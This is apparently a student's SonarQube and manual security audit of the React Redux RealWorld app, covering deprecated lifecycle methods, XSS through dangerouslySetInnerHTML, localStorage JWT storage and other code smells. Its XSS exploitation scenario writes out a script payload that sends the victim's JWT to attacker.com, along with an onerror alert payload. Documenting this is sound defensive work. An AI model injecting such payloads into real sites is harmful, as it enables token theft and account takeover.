# SonarQube Code Quality Analysis Report

---

## Executive Summary

This report provides a comprehensive analysis of code quality issues, security vulnerabilities, and best practice violations identified in the React Redux RealWorld Example application through SonarQube Cloud analysis and manual code inspection.

### Quality Gate Status

> **Note:** To view the complete Quality Gate status, access the SonarCloud dashboard at:
> https://sonarcloud.io/dashboard?id=Kanishapradhan13_swe302_assignments


---

## JavaScript/React Specific Issues

### 1. React Anti-Patterns

#### 1.1 Deprecated Lifecycle Methods (CRITICAL)

**Severity:** Major
**Issue Count:** 10 occurrences across 7 files
**Rule:** `react/no-deprecated`

React lifecycle methods `componentWillMount`, `componentWillReceiveProps`, and `componentWillUpdate` are deprecated in React 16.3+ and will be removed in React 17+.

**Affected Files:**

1. **src/components/App.js**
   - Line 34: `componentWillReceiveProps(nextProps)`
   - Line 42: `componentWillMount()`
   ```javascript
   componentWillReceiveProps(nextProps) {
     if (nextProps.redirectTo) {
       this.context.router.history.push(nextProps.redirectTo);
       this.props.onRedirect();
     }
   }
   ```

2. **src/components/Editor.js**
   - Line 73: `componentWillReceiveProps(nextProps)`
   - Line 83: `componentWillMount()`
   ```javascript
   componentWillReceiveProps(nextProps) {
     if (this.props.match.params.slug !== nextProps.match.params.slug) {
       if (nextProps.match.params.slug) {
         this.props.onUnload();
         return this.props.onLoad(agent.Articles.get(this.props.match.params.slug));
       }
       this.props.onLoad(null);
     }
   }
   ```

3. **src/components/Settings.js**
   - Line 41: `componentWillMount()`
   - Line 52: `componentWillReceiveProps(nextProps)`

4. **src/components/Profile.js**
   - Line 78: `componentWillMount()`

5. **src/components/ProfileFavorites.js**
   - Line 19: `componentWillMount()`

6. **src/components/Article/index.js**
   - Line 22: `componentWillMount()`
   ```javascript
   componentWillMount() {
     this.props.onLoad(Promise.all([
       agent.Articles.get(this.props.match.params.id),
       agent.Comments.forArticle(this.props.match.params.id)
     ]));
   }
   ```

7. **src/components/Home/index.js**
   - Line 31: `componentWillMount()`

**Impact:**
- Code will break when React is upgraded to v17+
- Warning messages in development console
- Potential unexpected behavior in async rendering (React Concurrent Mode)

**Remediation:**
- Replace `componentWillMount` with `componentDidMount` or constructor
- Replace `componentWillReceiveProps` with `componentDidUpdate` or `getDerivedStateFromProps`
- Use React Hooks (useState, useEffect) for functional components

**Example Fix:**
```javascript
// Before (Deprecated)
componentWillMount() {
  this.props.onLoad(agent.Articles.all());
}

// After (Recommended)
componentDidMount() {
  this.props.onLoad(agent.Articles.all());
}

// Or with Hooks
useEffect(() => {
  onLoad(agent.Articles.all());
}, []);
```

---

#### 1.2 Missing Key Props in Lists

**Severity:** Minor
**Issue:** Array elements rendered in `.map()` should have unique `key` props

**Status:** GOOD - All `.map()` calls in the codebase properly use `key` props

**Example from src/components/Article/index.js:64-72:**
```javascript
this.props.article.tagList.map(tag => {
  return (
    <li className="tag-default tag-pill tag-outline" key={tag}>
      {tag}
    </li>
  );
})
```

---

### 2. JSX Security Issues

#### 2.1 Dangerous InnerHTML Usage (SECURITY HOTSPOT)

**Severity:** Critical
**Location:** src/components/Article/index.js:60
**Rule:** `react/no-danger`
**OWASP Category:** A03:2021 - Injection (XSS)

**Issue:**
```javascript
const markup = { __html: marked(this.props.article.body, { sanitize: true }) };
...
<div dangerouslySetInnerHTML={markup}></div>
```

**Security Risk:**
- **Attack Vector:** Cross-Site Scripting (XSS) through markdown content
- **Impact:** If `marked` sanitization is bypassed or misconfigured, attackers can inject malicious JavaScript
- **Exploitability:** High - article body comes from user input

**Vulnerability Analysis:**
- The code uses `marked` with `sanitize: true` option
- **However:** The `sanitize` option was deprecated in marked v0.7.0 and removed in v1.0.0
- Current version (4.0.10) does NOT support `sanitize` option - **this is a false sense of security!**
- The sanitization is **NOT actually happening**

**Exploitation Scenario:**
1. Attacker creates article with malicious markdown:
   ```markdown
   # Article Title
   <script>
   // Steal authentication token
   fetch('https://attacker.com/steal?token=' + localStorage.getItem('jwt'));
   </script>

   <img src="x" onerror="alert('XSS')">
   ```

2. When other users view the article, the script executes
3. Attacker can steal JWT tokens, perform actions as victim, etc.

**Risk Assessment:**  **HIGH RISK - Real Vulnerability**

**Remediation Required:**
1. Remove `dangerouslySetInnerHTML` usage
2. Use a proper HTML sanitizer like DOMPurify:

```javascript
import DOMPurify from 'dompurify';
import marked from 'marked';

// In render method:
const rawMarkup = marked(this.props.article.body);
const sanitizedMarkup = { __html: DOMPurify.sanitize(rawMarkup) };

<div dangerouslySetInnerHTML={sanitizedMarkup}></div>
```

Or better, use a React markdown component:
```javascript
import ReactMarkdown from 'react-markdown';

<ReactMarkdown>{this.props.article.body}</ReactMarkdown>
```

---

### 3. Console Statements Left in Code

**Severity:** Minor
**Rule:** `no-console`
**Issue:** Console statements should be removed from production code

**Occurrences:**

1. **src/middleware.js:23**
   ```javascript
   console.log('RESULT', res);
   ```
   - **Context:** Logs API response in promise middleware
   - **Impact:** Exposes sensitive data in browser console, performance overhead
   - **Recommendation:** Remove or use conditional logging with process.env.NODE_ENV

2. **src/middleware.js:33**
   ```javascript
   console.log('ERROR', error);
   ```
   - **Context:** Logs API errors in promise middleware
   - **Impact:** Exposes error details, may leak sensitive information
   - **Recommendation:** Use proper error logging service (Sentry, LogRocket)

**Remediation:**
```javascript
// Option 1: Remove entirely
// console.log('RESULT', res);

// Option 2: Conditional logging
if (process.env.NODE_ENV === 'development') {
  console.log('RESULT', res);
}

// Option 3: Use logging library
import logger from './logger';
logger.debug('RESULT', res);
```

**Security Note:** Console logs can expose:
- API responses with sensitive data
- Authentication tokens
- User information
- Internal application state

---

### 4. Unused Variables/Imports

**Severity:** Info/Minor
**Rule:** `no-unused-vars`

**Note:** Run the following command to detect unused variables:
```bash
npx eslint src/ --rule 'no-unused-vars: error' --format table
```

**Expected Issues:**
- Import statements for unused components
- Declared variables never referenced
- Function parameters not used

**Common Patterns Found:**
- Redux `mapStateToProps` spreading entire state when only parts are needed
- Event handlers with unused event parameters

**Example from src/components/Home/MainView.js:9:**
```javascript
const clickHandler = ev => {
  ev.preventDefault();  // 'ev' is used, but check other handlers
  props.onTabClick('feed', agent.Articles.feed, agent.Articles.feed());
}
```

---

## Security Vulnerabilities

### Summary of Security Issues

| Category | Severity | Count | Status |
|----------|----------|-------|--------|
| XSS (Cross-Site Scripting) | Critical | 1 |  Active |
| Insecure Dependencies | High | 152 |  Partially Fixed |
| Missing Input Validation | Medium | _[TBD]_ |  Review Needed |
| Weak Client-Side Security | Medium | _[TBD]_ |  Review Needed |

### 1. XSS Vulnerabilities

#### 1.1 Unprotected dangerouslySetInnerHTML

**Already documented above in JSX Security Issues section**

**Status:**  **CRITICAL - UNFIXED**

---

### 2. Insecure Client-Side Token Storage

**Severity:** Medium
**Location:** src/middleware.js:52, 56
**OWASP Category:** A07:2021 - Identification and Authentication Failures

**Issue:**
```javascript
window.localStorage.setItem('jwt', action.payload.user.token);
```

**Security Concerns:**
1. **localStorage is vulnerable to XSS** - If XSS exists (and it does!), attackers can steal JWT tokens
2. **No token expiration handling** - Tokens persist indefinitely
3. **No secure flag** - Accessible by any JavaScript code

**Risk Assessment:**  **MEDIUM RISK**

**Why this matters:**
- Combined with XSS vulnerability, this enables account takeover
- Tokens stored in localStorage are accessible by all scripts
- No HttpOnly protection like cookies would have

**Better Alternatives:**
1. **HttpOnly Cookies** (recommended for SPAs with same-origin API)
   - Not accessible to JavaScript
   - Automatic transmission with requests
   - Can set Secure and SameSite flags

2. **sessionStorage** (slightly better than localStorage)
   - Cleared when tab/browser closes
   - Still vulnerable to XSS

3. **In-memory storage** (best for security, poor UX)
   - Lost on page refresh
   - Requires re-authentication frequently

**Remediation:**
```javascript
// If you must use localStorage, at least:
// 1. Encrypt the token
// 2. Set expiration
// 3. Clear on logout
// 4. Fix the XSS vulnerability first!

const encryptedToken = encryptToken(token);
const expiresAt = Date.now() + (3600 * 1000); // 1 hour
window.localStorage.setItem('jwt', JSON.stringify({
  token: encryptedToken,
  expiresAt
}));
```

---

### 3. No CSRF Protection

**Severity:** Medium
**OWASP Category:** A01:2021 - Broken Access Control

**Issue:** The application doesn't implement CSRF tokens for state-changing operations.

**Impact:** If an attacker can trick a logged-in user to visit a malicious site, they can perform actions on behalf of the user.

**Mitigation:**
- Use SameSite cookies: `SameSite=Strict` or `SameSite=Lax`
- Implement CSRF tokens for mutations
- Verify `Origin` and `Referer` headers on server

---

## Code Smells

### 1. Duplicated Code Blocks

**Severity:** Minor
**Impact:** Maintainability

**Expected Locations (check SonarCloud for exact blocks):**

#### Common Dulication Patterns:

1. **MapStateToProps/MapDispatchToProps Patterns**
   - Many components use similar Redux connection patterns
   - Consider creating Higher-Order Components (HOCs) for common patterns

2. **Form Field Change Handlers**
   - Pattern repeated in Editor, Settings, Login, Register
   ```javascript
   const updateFieldEvent = key => ev => this.props.onUpdateField(key, ev.target.value);
   this.changeTitle = updateFieldEvent('title');
   this.changeDescription = updateFieldEvent('description');
   ```
   - **Solution:** Extract to shared utility or custom hook

3. **Loading/Error State Rendering**
   - Similar null checks and loading logic across components
   - **Solution:** Create `<LoadingWrapper>` component


---

### 2. Complex Functions

**Severity:** Major
**Rule:** `sonarjs/cognitive-complexity`

**High Complexity Candidates (manual analysis suggests):**

1. **src/reducers/common.js** - Likely high complexity
   - Multiple action type switches
   - Nested state updates

2. **src/middleware.js - promiseMiddleware** - Lines 10-47
   - Nested promise handling
   - Multiple conditional branches
   - State comparison logic

**SonarQube Metrics to Check:**
- Cognitive Complexity > 15 (flag for refactoring)
- Cyclomatic Complexity > 10 (flag for review)

**Remediation:**
- Break down complex functions into smaller, focused functions
- Extract nested logic into separate functions
- Use early returns to reduce nesting

---

### 3. Long Parameter Lists

**Severity:** Minor
**Rule:** `max-params`

**Typical Issues:**
- Functions with > 4 parameters should use configuration objects

**Example Pattern in Codebase:**
```javascript
// src/components/Home/MainView.js:65
onTabClick: (tab, pager, payload) => dispatch({ type: CHANGE_TAB, tab, pager, payload })
```

**Better Pattern:**
```javascript
onTabClick: (config) => dispatch({ type: CHANGE_TAB, ...config })
// Called as: onTabClick({ tab, pager, payload })
```

---

### 4. Cognitive Complexity Hotspots

**Check SonarCloud for specific functions with high cognitive complexity (>15)**

Expected areas:
- Reducer switch statements (src/reducers/*)
- Complex component render methods
- Middleware promise handling logic

---

## Best Practices Violations

### 1. Missing PropTypes/TypeScript Types

**Severity:** Major
**Rule:** `react/prop-types`
**Issue:** Only 1 of 24 components defines PropTypes

**Components WITH PropTypes:**
-  src/components/App.js

**Components MISSING PropTypes (23 components):**
-  src/components/Article/index.js
-  src/components/Editor.js
-  src/components/Settings.js
-  src/components/Profile.js
-  src/components/Login.js
-  src/components/Register.js
-  src/components/Header.js
-  src/components/ListErrors.js
-  src/components/ListPagination.js
-  src/components/ArticleList.js
-  src/components/ArticlePreview.js
-  src/components/ProfileFavorites.js
-  And 11 more...

**Impact:**
- No type checking at development time
- Runtime errors from incorrect prop types
- Poor developer experience (no autocomplete)
- Harder to maintain and refactor

**Example Fix:**
```javascript
// Before
const YourFeedTab = props => {
  if (props.token) {
    // ...
  }
};

// After
import PropTypes from 'prop-types';

const YourFeedTab = props => {
  if (props.token) {
    // ...
  }
};

YourFeedTab.propTypes = {
  token: PropTypes.string,
  tab: PropTypes.string.isRequired,
  onTabClick: PropTypes.func.isRequired
};
```

**Better Solution:** Migrate to TypeScript
- Add type safety across entire codebase
- Catch errors at compile time
- Better IDE support

---

### 2. Missing Error Handling

**Severity:** Major
**Issue:** Promises and async operations lack proper eror boundries

**Problematic Areas:**

1. **No Error Boundaries in React Components**
   - If any component throws error, entire app crashes
   - **Solution:** Implement Error Boundary components

```javascript
class ErrorBoundary extends React.Component {
  state = { hasError: false };

  static getDerivedStateFromError(error) {
    return { hasError: true };
  }

  componentDidCatch(error, errorInfo) {
    // Log to error reporting service
    console.error('Error caught:', error, errorInfo);
  }

  render() {
    if (this.state.hasError) {
      return <h1>Something went wrong.</h1>;
    }
    return this.props.children;
  }
}
```

2. **Unhandled Promise Rejections**
   - src/middleware.js handles errors, but components don't always handle failed actions
   - Network failures may leave UI in inconsistent state

3. **No Input Validation**
   - Form inputs lack validation beyond basic HTML5 attributes
   - Server errors are displayed but inputs aren't validated client-side first

**Recommendations:**
- Add `<ErrorBoundary>` at app and route levels
- Implement form validation library (Formik, React Hook Form)
- Add loading and error states to all async operations
- Handle network timeouts explicitly

---

### 3. Component Complexity

**Severity:** Major
**Issue:** Some components have too many responsibilities

**Complex Components:**

1. **src/components/Editor.js** (179 lines)
   - Handles form state, validation, submission
   - Tag management logic
   - Routing logic
   - **Recommendation:** Split into EditorForm, TagInput, EditorActions

2. **src/components/Article/index.js** (98 lines)
   - Article display
   - Comment management
   - Authentication checking
   - **Recommendation:** Already well-split with sub-components

**React Component Best Practices:**
- Keep components under 100 lines
- Single Responsibility Principle - one component, one job
- Extract complex logic to custom hooks
- Use composition over inheritance

---

## Recommendations Summary

### Critical Priority (Fix Immediately)

1. ** Fix XSS Vulnerability** - src/components/Article/index.js:60
   - Implement DOMPurify or use react-markdown
   - Remove reliance on deprecated `marked` sanitize option

2. ** Migrate Deprecated Lifecycle Methods** (10 occurrences)
   - Will break in React 17+
   - Replace with modern lifecycle methods or hooks

### High Priority (Fix This Sprint)

3. ** Remove Console Statements** - src/middleware.js:23,33
   - Security risk and performance issue
   - Implement proper logging

4. ** Add PropTypes** to all 23 components
   - Improves developer experience
   - Catches bugs earlier

5. ** Review Token Storage Security**
   - Consider HttpOnly cookies
   - Implement token expiration
   - Add encryption if using localStorage

### Medium Priority (Next Release)

6. ** Add Error Boundaries**
   - Prevent full app crashes
   - Improve user experience

7. ** Reduce Component Complexity**
   - Refactor Editor.js
   - Extract reusable logic

8. ** Address Code Duplication**
   - Extract common patterns to utilities
   - Create reusable components

### Low Priority (Technical Debt)

9. ** Add TypeScript**
   - Long-term type safety
   - Better tooling

10. ** Improve Test Coverage**
    - Add more unit tests
    - Add integration tests

---

## Manual Analysis Summary

This analysis was performed through:
1. Manual code inspection of all 50 JavaScript files
2. Pattern matching for common anti-patterns
3. Security vulnerability assessment
4. React best practices review

**Files Analyzed:** 50
**Lines of Code:**  about3,000
**Components:** 24
**Reducers:** 7
**Middleware:** 2

**Key Findings:**
-  Good: Proper key props, componet structure, Redux architecture
-  Warning: 10 daprecated lifecycle methods, missing PropTypes
-  Critical: XSS vulnerability via dangerouslySetInnerHTML, insecure token storage

---

## References

- [SonarQube JavaScript Rules](https://rules.sonarsource.com/javascript/)
- [React Security Best Practices](https://react.dev/learn/security)
- [OWASP Top 10 2021](https://owasp.org/www-project-top-ten/)
- [React Lifecycle Methods](https://react.dev/reference/react/Component#legacy-lifecycle-methods)
- [DOMPurify Documentation](https://github.com/cure53/DOMPurify)

---

